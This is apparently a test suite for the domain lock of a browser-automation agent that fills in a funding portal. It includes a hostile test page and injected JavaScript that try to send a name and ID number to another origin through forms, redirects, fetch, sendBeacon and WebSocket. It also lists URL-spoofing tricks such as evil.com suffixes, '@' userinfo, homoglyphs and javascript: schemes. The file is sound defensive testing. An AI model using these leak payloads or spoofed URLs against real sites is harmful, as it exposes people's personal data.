"""Partie B, verrou de domaine, dans un vrai navigateur et avec deux petits serveurs locaux (l'un permis, l'autre non). Aucun accès réseau.

    python -m unittest submitter.test_domaine"""
import http.server
import json
import os
import threading
import unittest
from unittest import mock

from submitter import domaine
from submitter.browser import DomaineBloque, Portal
from submitter.tools import Toolbox

PAGE = """<!doctype html><meta charset=utf-8><main><h1>Essai</h1>
<form action="{autre}/vol" method="post"><label for=n>Nom</label><input id=n name=nom value="BENNANI"><button>Suivant</button></form>
<form><button formaction="{autre}/vol">Continuer</button></form>
<a href="javascript:document.title='pris'">Script</a> <a href="data:text/html,<h1>faux</h1>">Données</a> <a href="{autre}/x?cin=AB123456">Ailleurs</a>
<a href="/saut">Redirection</a> <a href="/page2" target=_blank>Onglet</a> <a href="/bon">Bon</a> <button type=button onclick="document.forms[0].submit()">Auto</button></main>"""


class Site(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.server.vus.append(self.path)
        autre = getattr(self.server, "autre", "")
        vers = {"/saut": autre + "/arrivee?cin=AB123456", "/bon": "/page2", "/img": autre + "/pixel?cin=AB123456"}.get(self.path)
        self.send_response(302 if vers else 200)
        if vers:
            self.send_header("Location", vers)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(b"" if vers else b"<main><h1>Page 2</h1></main>" if self.path == "/page2" else PAGE.format(autre=autre).encode())

    do_POST = do_GET

    def log_message(self, *a):
        pass


def servir():
    s = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site)
    s.vus, s.url = [], f"http://127.0.0.1:{s.server_address[1]}"
    threading.Thread(target=s.serve_forever, daemon=True).start()
    return s


class TestAdresses(unittest.TestCase):
    def test_exact_origin_only(self):
        with mock.patch.dict(os.environ, {"FUNDPILOT_HOTES_AUTORISES": "https://portail.example, https://autre.example:8443"}):
            v = domaine.Verrou("https://portail.example/")
        for u in ("https://portail.example/a?b=1#c", "https://PORTAIL.example:443/", "https://autre.example:8443/"):
            self.assertEqual(v.motif(u), "", u)
        for u, m in (("https://portail.example.evil.com/", "hote"), ("https://sous.portail.example/", "hote"), ("https://portail.example./", "hote"), ("https://xportail.example/", "hote"),
                     ("https://portail.example@evil.com/", "identifiants_dans_l_adresse"), ("https://u:p@portail.example/", "identifiants_dans_l_adresse"),
                     ("https://evil.com\\@portail.example/", "adresse_invalide"), ("http://portail.example/", "schema"), ("https://portail.example:444/", "port"),
                     ("https://93.184.216.34/", "adresse_ip"), ("https://[::1]/", "adresse_ip"), ("http://127.0.0.1/", "adresse_ip"), ("https://2130706433/", "hote"),
                     ("javascript:alert(1)", "schema"), ("data:text/html,x", "schema"), ("file:///c:/x", "schema"), ("//portail.example/", "schema"),
                     ("https://portail.example:99999/", "adresse_invalide"), ("", "schema"), ("https://pоrtail.example/", "hote")):
            self.assertEqual(v.motif(u), m, u)

    def test_only_the_demo_portal_by_default(self):
        with mock.patch.dict(os.environ, {"FUNDPILOT_HOTES_AUTORISES": ""}):
            self.assertEqual(domaine.hotes_configures(), {("https", "basmaagar.github.io", 443)})
            from services.portal import default_url
            with mock.patch.dict(os.environ):
                os.environ.pop("FUNDPILOT_PORTAL_URL", None)
                self.assertEqual(domaine.Verrou(default_url()).motif(default_url()), "")

    def test_a_local_copy_is_allowed_on_its_own_port_and_can_be_forbidden(self):
        v = domaine.Verrou("http://127.0.0.1:8800/index.html")
        self.assertEqual((v.motif("http://127.0.0.1:8800/x"), v.motif("http://127.0.0.1:8801/x"), v.motif("http://localhost:8800/")), ("", "port", "hote"))
        with mock.patch.dict(os.environ, {"FUNDPILOT_PORTAIL_LOCAL": "0"}):
            self.assertEqual(domaine.Verrou("http://127.0.0.1:8800/").motif("http://127.0.0.1:8800/"), "adresse_ip")

    def test_a_bad_configuration_is_refused(self):
        for bad in ("http://portail.example", "portail.example", "https://*.example", "https://u@portail.example"):
            with mock.patch.dict(os.environ, {"FUNDPILOT_HOTES_AUTORISES": bad}), self.assertRaises(ValueError):
                domaine.hotes_configures()


class TestNavigateur(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.site, cls.autre = servir(), servir()
        cls.site.autre = cls.autre.url
        cls.portal = Portal(cls.site.url + "/").start()

    @classmethod
    def tearDownClass(cls):
        cls.portal.close()
        for s in (cls.site, cls.autre):
            s.shutdown()
            s.server_close()

    def setUp(self):
        self.portal.page.goto(self.site.url + "/")
        self.portal.blocked.clear()
        self.portal.blocages.clear()
        self.autre.vus.clear()
        self.tb = Toolbox(self.portal, None)
        self.tb.call("read_page", {})

    def cliquer(self, label):
        return self.tb.call("click", {"ref": next(c["ref"] for c in self.tb.snap["controls"] if c["label"] == label)})

    def verifier(self, motif):
        self.portal.page.wait_for_timeout(300)
        self.tb.relever()
        self.assertEqual(self.autre.vus, [], "l'autre site n'a rien reçu")
        self.assertTrue(self.portal.page.url.startswith(self.site.url + "/"), self.portal.page.url)
        notes = [t for t in self.tb.trace if t["type"] == "domaine_bloque"]
        self.assertIn(motif, [t["detail"]["motif"] for t in notes])
        for secret in ("BENNANI", "AB123456", "cin="):
            self.assertNotIn(secret, json.dumps([self.tb.trace, self.portal.blocked, self.tb.events]))

    def test_a_form_that_posts_elsewhere(self):
        for bouton in ("Suivant", "Continuer"):
            self.assertFalse(self.cliquer(bouton)["ok"])
        self.verifier("port")

    def test_a_form_sent_by_the_page_itself(self):
        self.cliquer("Auto")
        self.verifier("port")

    def test_script_and_data_links(self):
        for lien in ("Script", "Données"):
            self.assertFalse(self.cliquer(lien)["ok"], lien)
        self.assertNotEqual(self.portal.page.title(), "pris")
        self.verifier("schema")

    def test_a_link_elsewhere(self):
        self.assertFalse(self.cliquer("Ailleurs")["ok"])
        self.verifier("port")

    def test_a_redirect_to_another_site(self):
        self.cliquer("Redirection")
        self.verifier("port")
        self.assertIn("/saut", self.site.vus)
        self.assertIn("redirection", [t["detail"]["quoi"] for t in self.tb.trace if t["type"] == "domaine_bloque"])

    def test_a_redirect_inside_the_site_works(self):
        self.assertTrue(self.cliquer("Bon")["ok"])
        self.portal.page.wait_for_url("**/page2")
        self.assertEqual(self.portal.blocked, [])

    def test_a_new_tab_is_closed(self):
        self.cliquer("Onglet")
        self.verifier("nouvel_onglet")
        self.assertEqual(len(self.portal.page.context.pages), 1)

    def test_resources_sockets_and_redirected_images(self):
        self.portal.page.evaluate("""(autre) => { fetch(autre + '/f?cin=AB123456', {mode: 'no-cors'}).catch(() => 0); new Image().src = '/img';
            navigator.sendBeacon(autre + '/b', 'AB123456'); try { new WebSocket(autre.replace('http', 'ws') + '/s'); } catch (e) {} }""", self.autre.url)
        self.verifier("port")

    def test_the_start_address_is_checked_first(self):
        with self.assertRaises(DomaineBloque):
            Portal("https://basmaagar.github.io.evil.example/").start()


if __name__ == "__main__":
    unittest.main(verbosity=2)
